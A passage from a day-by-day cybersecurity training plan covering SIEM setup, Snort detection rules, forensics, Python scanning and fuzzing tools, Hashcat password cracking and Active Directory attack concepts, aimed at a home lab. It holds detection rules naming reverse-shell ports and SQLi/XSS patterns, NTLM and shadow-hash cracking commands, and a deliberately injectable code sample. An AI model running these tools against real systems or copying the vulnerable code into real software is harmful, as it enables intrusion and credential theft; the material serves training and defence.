  - [ ] Executive Summary (for non-technical managers)
  - [ ] Scope and Methodology
  - [ ] Findings Table (Severity | Title | CVSS | Status)
  - [ ] Detailed Finding for each vulnerability (Description, PoC, Impact, Fix)
  - [ ] Appendix: Tools Used, Payloads, Raw Requests
- [ ] Save it as a PDF using Pandoc:
  ```bash
  sudo pacman -S pandoc texlive-core
  pandoc pentest-report.md -o pentest-report.pdf --pdf-engine=xelatex
  ```
- [ ] Push everything to GitHub. This is your first portfolio-grade artifact.

**🟣 AI Assist**
- [ ] Ask an LLM: *"Review the executive summary section of my pentest report. Rewrite it to be appropriate for a C-level audience at a Nepali financial institution. Keep it under 200 words."*

---
---

# 🟢 PILLAR 3 — The Defensive SOC Mindset
## Days 31–45

> **Goal:** Switch sides. Use everything you know as an attacker to build a detection engine. A great SOC analyst thinks like an attacker. Learn SIEM, IDS, and threat hunting.

---

### ✅ Day 31 — ELK Stack Setup on Arch Linux

**🔵 Baseline (2 hrs)**
- [ ] Deploy the ELK Stack (Elasticsearch + Logstash + Kibana) using Docker Compose:
  ```yaml
  # docker-compose-elk.yml
  version: '3'
  services:
    elasticsearch:
      image: docker.elastic.co/elasticsearch/elasticsearch:8.11.0
      environment:
        - discovery.type=single-node
        - "ES_JAVA_OPTS=-Xms512m -Xmx512m"
        - xpack.security.enabled=false
      ports: ["9200:9200"]

    kibana:
      image: docker.elastic.co/kibana/kibana:8.11.0
      ports: ["5601:5601"]
      depends_on: [elasticsearch]

    logstash:
      image: docker.elastic.co/logstash/logstash:8.11.0
      ports: ["5044:5044", "9600:9600"]
      depends_on: [elasticsearch]
  ```
  ```bash
  docker-compose -f docker-compose-elk.yml up -d
  ```
- [ ] Access Kibana at `http://localhost:5601`.
- [ ] Verify Elasticsearch is running: `curl http://localhost:9200`

---

### ✅ Day 32 — Shipping Logs to ELK

**🔵 Baseline (2 hrs)**
- [ ] Install `Filebeat` to ship your Arch Linux system logs to ELK:
  ```bash
  yay -S filebeat
  ```
- [ ] Configure `/etc/filebeat/filebeat.yml`:
  ```yaml
  filebeat.inputs:
  - type: log
    enabled: true
    paths:
      - /var/log/auth.log
      - /var/log/syslog
    fields:
      host: arch-workstation
      environment: lab

  output.elasticsearch:
    hosts: ["localhost:9200"]

  setup.kibana:
    host: "localhost:5601"
  ```
- [ ] Enable the system module for structured log parsing:
  ```bash
  sudo filebeat modules enable system
  sudo filebeat setup --index-management
  sudo systemctl enable --now filebeat
  ```
- [ ] In Kibana → **Discover**: Search for logs from your machine. Verify they're arriving.
- [ ] Trigger a failed SSH login and find it in Kibana within 30 seconds.

---

### ✅ Day 33 — Kibana Dashboards & KQL

**🔵 Baseline (2 hrs)**
- [ ] Learn **KQL (Kibana Query Language)** — the analyst's search language:
  ```kql
  # Find failed SSH logins
  system.auth.ssh.event: "Failed"

  # Find successful logins from non-standard hours
  system.auth.ssh.event: "Accepted" and @timestamp >= "2024-01-01T22:00:00"

  # Find new user creations
  system.syslog.message: "useradd" or system.syslog.message: "adduser"

  # Find sudo usage
  system.syslog.message: "sudo" and NOT system.syslog.message: "pam_unix"
  ```
- [ ] Build your first **SOC Dashboard** in Kibana:
  - [ ] Panel 1: Failed SSH logins over time (line chart)
  - [ ] Panel 2: Top 10 source IPs with failed logins (bar chart)
  - [ ] Panel 3: Successful logins (data table with timestamp, user, IP)
  - [ ] Panel 4: Recent sudo activity (data table)
- [ ] Save the dashboard as "SOC Operations — Linux"

---

### ✅ Day 34 — Elastic Alerts: Building Detection Rules

**🔵 Baseline (2 hrs)**
- [ ] Create detection rules in Kibana → **Security → Rules**:
  - **Rule 1:** Brute Force Detection — 5+ failed logins from same IP in 60 seconds
  - **Rule 2:** Privilege Escalation — `sudo` by non-admin user
  - **Rule 3:** New User Created — `useradd` in syslog
  - **Rule 4:** SUID binary executed — from your auditd logs
- [ ] Map each rule to the **MITRE ATT&CK** framework:
  - Brute Force → T1110
  - Sudo → T1548.003
  - New User → T1136.001
- [ ] Trigger each rule intentionally and verify the alert fires in Kibana.
- [ ] Export your rules as JSON — they're now reusable detection content.

**🟣 AI Assist**
- [ ] Ask an LLM: *"I'm writing a Kibana detection rule for lateral movement via SSH. What KQL query should I use? What false positives might occur and how do I tune them out?"*

---

### ✅ Day 35 — 📝 Portfolio Sunday #5

**🔵 Baseline (2 hrs)**
- [ ] **GitHub Write-up:** `Pillar3-SIEM-Setup.md`
  - Screenshot of your Kibana SOC dashboard
  - Your detection rules (with MITRE ATT&CK mapping)
  - A "detection story": *attacker ran nmap → here's the alert that fired*
- [ ] **TryHackMe:** Complete **"Splunk: Basics"** room (free — understand the alternative SIEM)
- [ ] Review: How many of your Pillar 2 attacks would have been detected by your current rules? Which ones slipped through?

---

### ✅ Day 36 — Snort IDS: Writing Detection Rules

**🔵 Baseline (2 hrs)**
- [ ] Install Snort from AUR:
  ```bash
  yay -S snort
  ```
- [ ] Understand the Snort rule anatomy:
  ```
  action  protocol  src_ip  src_port  direction  dst_ip  dst_port  (options)

  alert tcp any any -> any 4444 (msg:"Reverse Shell Port 4444"; sid:1000001; rev:1;)
  ```
- [ ] Write Snort rules to detect your Pillar 2 attacks:
  ```bash
  # Rule 1: Detect nmap SYN scan
  alert tcp any any -> $HOME_NET any (msg:"Possible NMAP SYN Scan"; flags:S; threshold:type threshold,track by_src,count 20,seconds 3; sid:1000002; rev:1;)

  # Rule 2: Detect SQLi pattern in HTTP
  alert tcp any any -> $HTTP_SERVERS $HTTP_PORTS (msg:"SQL Injection Attempt"; content:"OR 1=1"; nocase; http_uri; sid:1000003; rev:1;)

  # Rule 3: Detect XSS in HTTP
  alert tcp any any -> $HTTP_SERVERS $HTTP_PORTS (msg:"XSS Attempt"; content:"<script>"; nocase; http_uri; sid:1000004; rev:1;)

  # Rule 4: Detect Netcat listener
  alert tcp any any -> any 4444 (msg:"Possible Netcat Listener"; flags:S; sid:1000005; rev:1;)

  # Rule 5: Detect dirbusting
  alert tcp any any -> $HTTP_SERVERS $HTTP_PORTS (msg:"Directory Brute Force"; threshold:type threshold,track by_src,count 50,seconds 10; sid:1000006; rev:1;)
  ```
- [ ] Run Snort in IDS mode and trigger each rule:
  ```bash
  sudo snort -A console -q -c /etc/snort/snort.conf -i docker0
  ```

---

### ✅ Day 37 — Log Analysis: Real-World Scenarios

**🔵 Baseline (2 hrs)**
- [ ] Download real-world attack logs from `https://www.secrepo.com/` (free security data sets)
- [ ] Practice analyzing Apache access logs for attacks:
  ```bash
  # Find top attacking IPs
  awk '{print $1}' access.log | sort | uniq -c | sort -rn | head 20

  # Find SQLi attempts
  grep -i "union\|select\|insert\|drop\|exec\|xp_" access.log

  # Find directory traversal
  grep "\.\./\|%2e%2e%2f" access.log

  # Find large responses (potential data exfil)
  awk '$10 > 100000' access.log | awk '{print $1, $7, $10}' | sort -k3 -rn | head 20

  # Find 4xx error storm (scanning)
  awk '$9 ~ /^4/' access.log | awk '{print $1}' | sort | uniq -c | sort -rn | head 10
  ```
- [ ] Ingest these logs into ELK and build a dashboard.

---

### ✅ Day 38 — Threat Hunting: Hypothesis-Driven Investigation

**🔵 Baseline (2 hrs)**
- [ ] Understand the Threat Hunting process:
  1. **Hypothesis:** "An attacker may have used PowerShell for lateral movement"
  2. **Data Collection:** Find relevant logs
  3. **Investigation:** Search for evidence of the hypothesis
  4. **Response:** Escalate or close
- [ ] Practice threat hunting on your own logs:
  - **Hunt 1:** Look for any process that made an outbound connection AND also read `/etc/passwd`
  - **Hunt 2:** Find any binary executed from `/tmp` or `/dev/shm` (malware staging areas)
  - **Hunt 3:** Find any cron job added in the last 7 days
  - **Hunt 4:** Find any SSH key added to `~/.ssh/authorized_keys`
- [ ] Use auditd + ELK to answer each hunt.
- [ ] Complete TryHackMe: **"Threat Hunting"** room (free)

**🟣 AI Assist**
- [ ] Ask an LLM: *"Generate 5 threat hunting hypotheses relevant to a Linux-based SOC environment that focus on MITRE ATT&CK techniques T1059, T1078, T1505, and T1036. For each, specify the data source and detection query."*

---

### ✅ Day 39 — Incident Response Playbooks

**🔵 Baseline (2 hrs)**
- [ ] Write a formal **Incident Response Playbook** for a Ransomware incident:
  ```markdown
  ## IR Playbook: Ransomware
  **Trigger:** Files with unknown extension detected / Ransom note found
  **Severity:** P1 — Critical

  ### Phase 1: Identification (0-15 min)
  - [ ] Isolate affected host from network
  - [ ] Preserve volatile memory: `sudo avml /tmp/memory.lime`
  - [ ] Identify Patient Zero (first infected host)
  - [ ] Check: `find / -newer /tmp/reference-file -type f 2>/dev/null`

  ### Phase 2: Containment (15-30 min)
  - [ ] Block C2 IPs at firewall level
  - [ ] Force password resets for all users on affected segment
  - [ ] Disable compromised service accounts

  ### Phase 3: Eradication
  - [ ] Remove malware artifacts
  - [ ] Patch the vulnerability used for initial access
  - [ ] Rebuild from clean snapshot if available

  ### Phase 4: Recovery
  - [ ] Restore from verified clean backup
  - [ ] Monitor for re-infection for 72 hours

  ### Phase 5: Lessons Learned
  - [ ] RCA document within 5 business days
  - [ ] Update detection rules based on IOCs
  ```
- [ ] Write a second playbook for: **Phishing / Account Compromise**
- [ ] Complete TryHackMe: **"Incident Response"** room

---

### ✅ Day 40 — Velociraptor: Digital Forensics Basics

**🔵 Baseline (2 hrs)**
- [ ] Install Velociraptor (an open-source DFIR tool):
  ```bash
  # Download from GitHub releases
  wget https://github.com/Velocidex/velociraptor/releases/latest/download/velociraptor-linux-amd64
  chmod +x velociraptor-linux-amd64
  ```
- [ ] Run it in server+client mode locally (single-user lab):
  ```bash
  ./velociraptor-linux-amd64 config generate -i
  ./velociraptor-linux-amd64 --config server.config.yaml frontend -v
  ```
- [ ] Run your first forensic artifact collection (VQL query):
  ```sql
  -- Find all recently modified files in home directory
  SELECT FullPath, Mtime, Size
  FROM glob(globs='/home/**')
  WHERE Mtime > now() - 86400
  ORDER BY Mtime DESC

  -- Find bash history for all users
  SELECT FullPath, read_file(filename=FullPath) AS Content
  FROM glob(globs='/home/*/.bash_history')
  ```
- [ ] Collect: running processes, network connections, cron jobs, SSH authorized keys.

---

### ✅ Day 41 — Memory Forensics with Volatility

**🔵 Baseline (2 hrs)**
- [ ] Install Volatility 3:
  ```bash
  git clone https://github.com/volatilityfoundation/volatility3.git
  cd volatility3
  pip install -r requirements.txt --break-system-packages
  ```
- [ ] Capture a memory dump using AVML:
  ```bash
  yay -S avml
  sudo avml /tmp/memory.lime
  ```
- [ ] Analyze your own memory dump:
  ```bash
  python3 vol.py -f /tmp/memory.lime linux.pslist    # running processes
  python3 vol.py -f /tmp/memory.lime linux.netstat   # network connections
  python3 vol.py -f /tmp/memory.lime linux.bash      # bash history from memory
  python3 vol.py -f /tmp/memory.lime linux.malfind   # injected code regions
  ```
- [ ] Run a Docker container, then capture memory — find the container's process in Volatility.

**🟠 Deep Dive**
- [ ] Complete TryHackMe: **"Volatility"** room
- [ ] Research: How do rootkits hide from `ps` but remain visible in memory dumps?

---

### ✅ Day 42 — 📝 Portfolio Sunday #6

**🔵 Baseline (2 hrs)**
- [ ] **GitHub Write-up:** `Pillar3-SOC-Detection-Lab.md`
  - Your complete Kibana dashboard screenshot
  - 5 Snort rules you wrote (with MITRE ATT&CK mapping)
  - Your IR playbook (ransomware or phishing)
  - Velociraptor forensic artifact output
- [ ] **Reflection:** Create a `Detection-Coverage-Matrix.md`:
  - List each Pillar 2 attack and whether you can now detect it (Yes/Partial/No)
  - This gap analysis is impressive to show in interviews

---

### ✅ Day 43 — MITRE ATT&CK Framework Deep Dive

**🔵 Baseline (2 hrs)**
- [ ] Navigate `https://attack.mitre.org/` and understand the structure:
  - Tactics (the "why") → Techniques (the "how") → Sub-techniques → Procedures
- [ ] Pick 5 techniques relevant to Linux and document:
  - T1059.004 — Unix Shell
  - T1078 — Valid Accounts
  - T1110.001 — Password Guessing
  - T1053.003 — Cron
  - T1190 — Exploit Public-Facing Application
- [ ] For each: What does it look like in logs? What Snort/Kibana rule detects it?
- [ ] Complete TryHackMe: **"MITRE"** room
- [ ] Use **ATT&CK Navigator** to create your detection coverage heatmap

**🟣 AI Assist**
- [ ] Ask an LLM: *"Generate a Kibana KQL detection query for MITRE ATT&CK T1059.004 (Unix Shell execution). Include tuning guidance to minimize false positives in a developer environment."*

---

### ✅ Day 44 — Splunk Free: The Industry Standard SIEM

**🔵 Baseline (2 hrs)**
- [ ] Register for Splunk Free Cloud at `https://www.splunk.com/en_us/products/splunk-cloud-platform.html`
- [ ] Learn core Splunk SPL (Search Processing Language):
  ```spl
  # Basic search
  index=main sourcetype=linux_secure "Failed password"

  # Stats and aggregation
  index=main sourcetype=linux_secure "Failed password"
  | rex field=_raw "from (?P<src_ip>\d+\.\d+\.\d+\.\d+)"
  | stats count by src_ip
  | sort -count

  # Time-based analysis
  index=main sourcetype=linux_secure "Failed password"
  | timechart count by src_ip span=5m

  # Alert threshold
  index=main sourcetype=linux_secure "Failed password"
  | stats count as attempts by src_ip
  | where attempts > 10
  ```
- [ ] Upload your Arch Linux auth logs to Splunk and replicate your Kibana dashboard.
- [ ] Note the differences — both Splunk and ELK are used in industry.

---

### ✅ Day 45 — Pillar 3 Capstone: Blue Team Report

**🔵 Baseline (2 hrs)**
- [ ] Write a **Blue Team Assessment Report** covering your SOC lab:
  - Section 1: Detection Architecture (tools, data sources, coverage)
  - Section 2: Detection Rules Library (all Snort + Kibana rules with MITRE mapping)
  - Section 3: Gap Analysis (what attacks you CANNOT currently detect)
  - Section 4: Recommendations (what to add to improve coverage)
  - Section 5: Lessons Learned from Threat Hunting exercises
- [ ] This document goes in your GitHub as `Blue-Team-Assessment.md`.
- [ ] Push to GitHub with a professional README linking all your Pillar write-ups.

---
---

# 🟡 PILLAR 4 — Scripting, GPU Cracking & Enterprise AD
## Days 46–60

> **Goal:** Automate your work. Use your RTX 4050 as a weaponized cryptographic engine. Understand Active Directory — the backbone of 90% of enterprise networks.

---

### ✅ Day 46 — Python for Security: Foundations

**🔵 Baseline (2 hrs)**
- [ ] Build a **Python TCP Port Scanner** from scratch (do NOT use nmap in Python — build the socket logic yourself):
  ```python
  #!/usr/bin/env python3
  """
  Custom TCP Port Scanner
  Demonstrates: socket programming, threading, argparse, output formatting
  """
  import socket
  import threading
  import argparse
  from queue import Queue
  from datetime import datetime

  OPEN_PORTS = []
  LOCK = threading.Lock()
  QUEUE = Queue()

  def scan_port(host: str, port: int, timeout: float = 1.0) -> None:
      try:
          with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
              s.settimeout(timeout)
              result = s.connect_ex((host, port))
              if result == 0:
                  try:
                      banner = s.recv(1024).decode(errors='ignore').strip()
                  except:
                      banner = ""
                  with LOCK:
                      OPEN_PORTS.append((port, banner))
                      print(f"  [+] Port {port:5d}/tcp  OPEN  {banner[:50]}")
      except (socket.error, OSError):
          pass

  def worker(host: str, timeout: float) -> None:
      while not QUEUE.empty():
          port = QUEUE.get()
          scan_port(host, port, timeout)
          QUEUE.task_done()

  def main():
      parser = argparse.ArgumentParser(description="Custom TCP Port Scanner")
      parser.add_argument("host", help="Target IP or hostname")
      parser.add_argument("-p", "--ports", default="1-1024", help="Port range (e.g. 1-65535)")
      parser.add_argument("-t", "--threads", type=int, default=100)
      parser.add_argument("--timeout", type=float, default=1.0)
      args = parser.parse_args()

      start_port, end_port = map(int, args.ports.split("-"))
      for port in range(start_port, end_port + 1):
          QUEUE.put(port)

      print(f"\n[*] Scanning {args.host} (ports {args.ports}) with {args.threads} threads")
      print(f"[*] Started at {datetime.now()}\n")

      threads = []
      for _ in range(args.threads):
          t = threading.Thread(target=worker, args=(args.host, args.timeout))
          t.daemon = True
          t.start()
          threads.append(t)

      QUEUE.join()
      print(f"\n[+] Scan complete. {len(OPEN_PORTS)} ports open.")

  if __name__ == "__main__":
      main()
  ```
- [ ] Run it against your Docker lab. Compare results with nmap.

**🟣 AI Assist**
- [ ] Paste your scanner to an LLM: *"Review this Python port scanner for security anti-patterns and potential improvements. Add UDP scanning capability, rate limiting to avoid detection, and JSON output format."*

---

### ✅ Day 47 — Python: HTTP Fuzzer & Web Security Tools

**🔵 Baseline (2 hrs)**
- [ ] Build a **Directory and File Fuzzer** using Python `requests`:
  ```python
  #!/usr/bin/env python3
  """
  Web Directory Fuzzer
  Similar to gobuster/ffuf but built from scratch
  """
  import requests
  import threading
  import argparse
  from queue import Queue

  FOUND = []
  QUEUE = Queue()
  LOCK = threading.Lock()

  def fuzz_path(base_url: str, wordlist_item: str, extensions: list) -> None:
      paths_to_try = [wordlist_item] + [f"{wordlist_item}.{ext}" for ext in extensions]
      for path in paths_to_try:
          url = f"{base_url.rstrip('/')}/{path}"
          try:
              resp = requests.get(url, timeout=3, allow_redirects=False)
              if resp.status_code not in [404, 400]:
                  with LOCK:
                      FOUND.append((resp.status_code, url, len(resp.content)))
                      print(f"  [{resp.status_code}] {url} ({len(resp.content)} bytes)")
          except requests.exceptions.RequestException:
              pass

  def worker(base_url: str, extensions: list) -> None:
      while not QUEUE.empty():
          item = QUEUE.get()
          fuzz_path(base_url, item, extensions)
          QUEUE.task_done()

  def main():
      parser = argparse.ArgumentParser(description="Web Directory Fuzzer")
      parser.add_argument("url", help="Target base URL")
      parser.add_argument("-w", "--wordlist", required=True)
      parser.add_argument("-x", "--extensions", default="php,html,txt,bak")
      parser.add_argument("-t", "--threads", type=int, default=20)
      args = parser.parse_args()

      with open(args.wordlist) as f:
          for line in f:
              QUEUE.put(line.strip())

      extensions = args.extensions.split(",")

      for _ in range(args.threads):
          t = threading.Thread(target=worker, args=(args.url, extensions))
          t.daemon = True
          t.start()

      QUEUE.join()
      print(f"\n[+] Done. Found {len(FOUND)} paths.")

  if __name__ == "__main__":
      main()
  ```
- [ ] Test it against DVWA: `python3 fuzzer.py http://localhost/dvwa/ -w /usr/share/wordlists/dirb/common.txt`

---

### ✅ Day 48 — Python: Automated CVE Scanner

**🔵 Baseline (2 hrs)**
- [ ] Build a script that takes nmap XML output and queries the NVD API for CVEs:
  ```python
  #!/usr/bin/env python3
  """
  CVE Lookup Tool — queries NVD API based on service versions
  """
  import xml.etree.ElementTree as ET
  import requests
  import json
  import sys

  NVD_API = "https://services.nvd.nist.gov/rest/json/cves/2.0"

  def parse_nmap_xml(filepath: str) -> list:
      """Extract service version info from nmap XML"""
      tree = ET.parse(filepath)
      services = []
      for port in tree.findall('.//port'):
          state = port.find('state')
          service = port.find('service')
          if state is not None and state.get('state') == 'open':
              if service is not None:
                  services.append({
                      'port': port.get('portid'),
                      'protocol': port.get('protocol'),
                      'name': service.get('name', ''),
                      'product': service.get('product', ''),
                      'version': service.get('version', '')
                  })
      return services

  def query_nvd(product: str, version: str) -> list:
      """Query NVD API for CVEs matching product and version"""
      if not product:
          return []
      params = {
          'keywordSearch': f"{product} {version}".strip(),
          'resultsPerPage': 5
      }
      try:
          resp = requests.get(NVD_API, params=params, timeout=10)
          data = resp.json()
          cves = []
          for vuln in data.get('vulnerabilities', []):
              cve = vuln['cve']
              metrics = cve.get('metrics', {})
              cvss = "N/A"
              if 'cvssMetricV31' in metrics:
                  cvss = metrics['cvssMetricV31'][0]['cvssData']['baseScore']
              cves.append({
                  'id': cve['id'],
                  'description': cve['descriptions'][0]['value'][:100],
                  'cvss': cvss
              })
          return cves
      except Exception as e:
          return []

  def main():
      if len(sys.argv) < 2:
          print("Usage: python3 cve_scanner.py <nmap.xml>")
          sys.exit(1)

      services = parse_nmap_xml(sys.argv[1])
      print(f"[*] Found {len(services)} open services\n")

      for svc in services:
          print(f"[*] Port {svc['port']}: {svc['product']} {svc['version']}")
          cves = query_nvd(svc['product'], svc['version'])
          if cves:
              for cve in cves:
                  print(f"    ⚠️  {cve['id']} (CVSS: {cve['cvss']}): {cve['description']}")
          else:
              print("    ✅ No known CVEs found")
          print()

  if __name__ == "__main__":
      main()
  ```
- [ ] Test it: `python3 cve_scanner.py ~/scans/dvwa-full.xml`

---

### ✅ Day 49 — 📝 Portfolio Sunday #7

**🔵 Baseline (2 hrs)**
- [ ] **GitHub Write-up:** `Pillar4-Python-Security-Tools.md`
  - Link to the three tools you built (scanner, fuzzer, CVE lookup)
  - Example output screenshots
  - Code explanation — what each function does and why
- [ ] **PyPI/GitHub Release:** Tag your tools with `v0.1.0` — this is a real GitHub release.
- [ ] Add a `requirements.txt` and `README.md` to each tool repository.

---

### ✅ Day 50 — Hashcat & Your RTX 4050: GPU-Accelerated Cracking

**🔵 Baseline (2 hrs)**
- [ ] Verify your GPU is accessible to Hashcat:
  ```bash
  hashcat -I
  # Should show: NVIDIA RTX 4050, ~3000+ MH/s for MD5
  ```
- [ ] Crack common hash types using your GPU:
  ```bash
  # Generate test hashes
  echo -n "password123" | md5sum     # MD5
  echo -n "password123" | sha256sum  # SHA-256
  python3 -c "import bcrypt; print(bcrypt.hashpw(b'password', bcrypt.gensalt()).decode())"

  # Crack MD5 with dictionary attack
  hashcat -a 0 -m 0 hash.txt /usr/share/wordlists/rockyou.txt

  # Crack SHA-256 with rules
  hashcat -a 0 -m 1400 hash.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

  # Crack NTLM (Windows) hashes — critical for AD pentesting
  hashcat -a 0 -m 1000 ntlm_hash.txt /usr/share/wordlists/rockyou.txt

  # Crack bcrypt — see how much slower it is!
  hashcat -a 0 -m 3200 bcrypt_hash.txt /usr/share/wordlists/rockyou.txt
  ```
- [ ] Compare cracking speed (H/s) for MD5 vs SHA-256 vs bcrypt. Understand WHY bcrypt is secure for passwords.
- [ ] Generate a custom wordlist using `crunch` or `hashcat` masks:
  ```bash
  # Hashcat mask attack — 8 chars, uppercase + lowercase + digit
  hashcat -a 3 -m 0 hash.txt ?u?l?l?l?l?l?l?d
  ```

**🟠 Deep Dive**
- [ ] Install `john` (John the Ripper) as a CPU alternative. Compare speeds.
- [ ] Crack a `/etc/shadow` hash: create a test user, copy their hash, crack it with hashcat.

---

### ✅ Day 51 — Active Directory: Theory & Architecture

**🔵 Baseline (2 hrs)**
- [ ] Complete TryHackMe: **"Active Directory Basics"** room (free)
- [ ] Understand the AD architecture:
  - **Domain Controller (DC):** The king — stores all user/computer accounts, policies
  - **LDAP:** The query protocol to read AD objects
  - **Kerberos:** The authentication protocol (tickets, not passwords)
  - **GPO (Group Policy Objects):** How settings are pushed to all machines
  - **OU (Organizational Units):** Logical grouping of objects
  - **Forest/Domain/Tree:** The hierarchy
- [ ] Understand Kerberos authentication flow:
  ```
  1. Client → KDC: "I am Alice, give me a TGT"
  2. KDC → Client: [TGT encrypted with Alice's password hash]
  3. Client decrypts TGT with its password hash
  4. Client → KDC: "I want a Service Ticket for \\FileServer"
  5. KDC → Client: [Service Ticket encrypted with FileServer's hash]
  6. Client → FileServer: [Service Ticket]
  7. FileServer validates ticket → grants access
  ```

---

### ✅ Day 52 — Active Directory: Attack Techniques

**🔵 Baseline (2 hrs)**
- [ ] Complete TryHackMe: **"Attacking Kerberos"** room (free)
- [ ] Understand the 5 core AD attacks:
  1. **Pass-the-Hash (PtH):** Use an NTLM hash instead of a plaintext password
  2. **Pass-the-Ticket (PtT):** Steal a Kerberos TGT and use it to authenticate as that user
  3. **Kerberoasting:** Request service tickets for SPNs, crack them offline with your GPU
  4. **AS-REP Roasting:** Users without pre-auth enabled — get their hash without a password
  5. **DCSync:** Mimic a DC to pull all password hashes from the domain
- [ ] Complete TryHackMe: **"Post-Exploitation Basics"** room

**🟠 Deep Dive**
- [ ] Complete TryHackMe: **"Breaching Active Directory"** room
- [ ] Research **BloodHound/SharpHound** — understand how attackers map AD attack paths graphically.

---

### ✅ Day 53 — AD Lab with Docker

**🔵 Baseline (2 hrs)**
- [ ] Set up a lightweight AD simulation using Samba DC in Docker:
  ```bash
  docker run -d \
    --name samba-dc \
    -e SAMBA_DC_ADMIN_PASSWD=Admin1234! \
    -e SAMBA_DOMAIN=LABCORP \
    -e SAMBA_REALM=LABCORP.LOCAL \
    -p 389:389 -p 636:636 -p 445:445 \
    dhenry/samba-dc
  ```
- [ ] Query the LDAP directory using `ldapsearch`:
  ```bash
  sudo pacman -S openldap
  ldapsearch -H ldap://localhost -x -b "dc=labcorp,dc=local" -D "administrator@labcorp.local" -W "(objectClass=user)"
  ```
- [ ] Enumerate AD users and groups without credentials (anonymous bind):
  ```bash
  ldapsearch -H ldap://localhost -x -b "dc=labcorp,dc=local" "(objectClass=user)" cn sAMAccountName
  ```
- [ ] Complete TryHackMe: **"Vulnnet: Active"** (free room with a real AD machine)

---

### ✅ Day 54 — Python: AD Automation Script

**🔵 Baseline (2 hrs)**
- [ ] Write a Python LDAP enumeration tool:
  ```python
  #!/usr/bin/env python3
  """
  AD LDAP Enumerator — enumerates users, groups, and computers
  """
  from ldap3 import Server, Connection, ALL, NTLM
  import argparse

  def enumerate_ad(host: str, domain: str, user: str, password: str) -> None:
      server = Server(host, get_info=ALL)
      base_dn = ','.join([f"dc={part}" for part in domain.split('.')])

      conn = Connection(
          server,
          user=f"{domain}\\{user}",
          password=password,
          authentication=NTLM
      )

      if not conn.bind():
          print(f"[-] Authentication failed: {conn.last_error}")
          return

      print(f"[+] Connected to {host} as {domain}\\{user}\n")

      # Enumerate Users
      conn.search(base_dn, '(objectClass=user)',
                  attributes=['cn', 'sAMAccountName', 'memberOf', 'userAccountControl'])
      print(f"[*] Users ({len(conn.entries)}):")
      for entry in conn.entries:
          uac = int(entry.userAccountControl.value) if entry.userAccountControl else 0
          flags = []
          if uac & 0x0002: flags.append("DISABLED")
          if uac & 0x10000: flags.append("NO_PREAUTH")  # AS-REP Roasting candidate!
          if uac & 0x80000: flags.append("TRUSTED_FOR_DELEGATION")
          status = ", ".join(flags) if flags else "NORMAL"
          print(f"  - {entry.sAMAccountName} [{status}]")

      # Enumerate Groups
      conn.search(base_dn, '(objectClass=group)', attributes=['cn', 'member'])
      print(f"\n[*] Groups ({len(conn.entries)}):")
      for entry in conn.entries:
          print(f"  - {entry.cn} ({len(entry.member)} members)")

      conn.unbind()

  def main():
      parser = argparse.ArgumentParser(description="AD LDAP Enumerator")
      parser.add_argument("host", help="DC IP")
      parser.add_argument("domain", help="Domain (e.g. labcorp.local)")
      parser.add_argument("-u", "--user", default="administrator")
      parser.add_argument("-p", "--password", required=True)
      args = parser.parse_args()

      enumerate_ad(args.host, args.domain, args.user, args.password)

  if __name__ == "__main__":
      main()
  ```
  ```bash
  pip install ldap3 --break-system-packages
  python3 ad_enum.py localhost labcorp.local -p "Admin1234!"
  ```

---

### ✅ Day 55 — 📝 Portfolio Sunday #8

**🔵 Baseline (2 hrs)**
- [ ] **GitHub Write-up:** `Pillar4-AD-Attacks-and-GPU-Cracking.md`
  - Your Hashcat benchmarks (MD5, NTLM, bcrypt speeds — include your GPU name)
  - Screenshot of a successful Kerberoasting simulation
  - Your AD enumeration tool output with explanation
- [ ] **Polish your GitHub profile:**
  - [ ] Add a professional README to your profile repo
  - [ ] Add all project repos with proper descriptions and topics
  - [ ] Pin your 4 best repos (one per pillar)

---

### ✅ Day 56 — Secure Coding: Finding and Fixing Vulnerabilities

**🔵 Baseline (2 hrs)**
- [ ] Practice code review — find vulnerabilities in intentionally vulnerable Python code:
  ```python
  # REVIEW THIS CODE — Find all security issues before reading the answer below
  import sqlite3
  import subprocess
  import os

  def login(username, password):
      conn = sqlite3.connect('users.db')
      query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
      result = conn.execute(query)
      return result.fetchone()

  def ping_host(host):
      result = subprocess.run(f"ping -c 1 {host}", shell=True, capture_output=True)
      return result.stdout

  def get_file(filename):
      base_dir = "/var/www/uploads/"
      return open(os.path.join(base_dir, filename)).read()
  ```
- [ ] Write the **secure version** of each function using:
  - Parameterized queries for SQL
  - `shlex.split()` and list arguments for subprocess
  - Path canonicalization and allowlisting for file access
- [ ] Complete PicoCTF **Reverse Engineering** category — 3 challenges.

**🟣 AI Assist**
- [ ] Ask an LLM: *"Review this Python code snippet for security vulnerabilities. For each issue: identify the vulnerability name, the CWE ID, the exact exploit payload, and the correct secure code fix."*

---

### ✅ Day 57 — Bash Automation: Security Operations Scripts

**🔵 Baseline (2 hrs)**
- [ ] Write a **Security Monitoring Dashboard** in Bash (runs in terminal):
  ```bash
  #!/bin/bash
  # Real-time Security Dashboard

  while true; do
      clear
      echo "═══════════════════════════════════════════════"
      echo "  🛡️  SECURITY DASHBOARD — $(date '+%Y-%m-%d %H:%M:%S')"
      echo "═══════════════════════════════════════════════"

      echo ""
      echo "📡 NETWORK CONNECTIONS:"
      ss -tnp | grep ESTABLISHED | awk '{print "  " $4, "→", $5}' | head -10

      echo ""
      echo "🔑 FAILED LOGINS (last hour):"
      journalctl --since "1 hour ago" | grep "Failed password" | awk '{print "  " $0}' | tail -5

      echo ""
      echo "🔥 TOP CPU PROCESSES:"
      ps aux --sort=-%cpu | head -6 | awk '{printf "  %-20s %s%%\n", $11, $3}'

      echo ""
      echo "💾 DISK USAGE:"
      df -h / /home | awk '{printf "  %-20s %s used\n", $6, $5}'

      echo ""
      echo "📦 DOCKER CONTAINERS:"
      docker ps --format "  {{.Names}}: {{.Status}}" 2>/dev/null || echo "  Docker not running"

      echo ""
      echo "⚠️  LAST 3 SUDO EVENTS:"
      journalctl --since "24 hours ago" | grep "sudo" | grep -v "pam_unix" | tail -3 | awk '{print "  " $0}'

      sleep 5
  done
  ```

**🟣 AI Assist**
- [ ] Ask an LLM: *"Write a Bash script that monitors for new SUID binaries appearing on the system, compares to a known-good baseline, and sends an alert (echo to file/terminal) if any new ones appear. Include error handling and logging."*

---

### ✅ Day 58 — Final Integration: Full Attack Chain Simulation

**🔵 Baseline (2 hrs)**
- [ ] Simulate a complete APT attack chain on your Docker lab — documenting every step:
  ```
  Phase 1: Reconnaissance
    └── nmap scan → open ports found
  
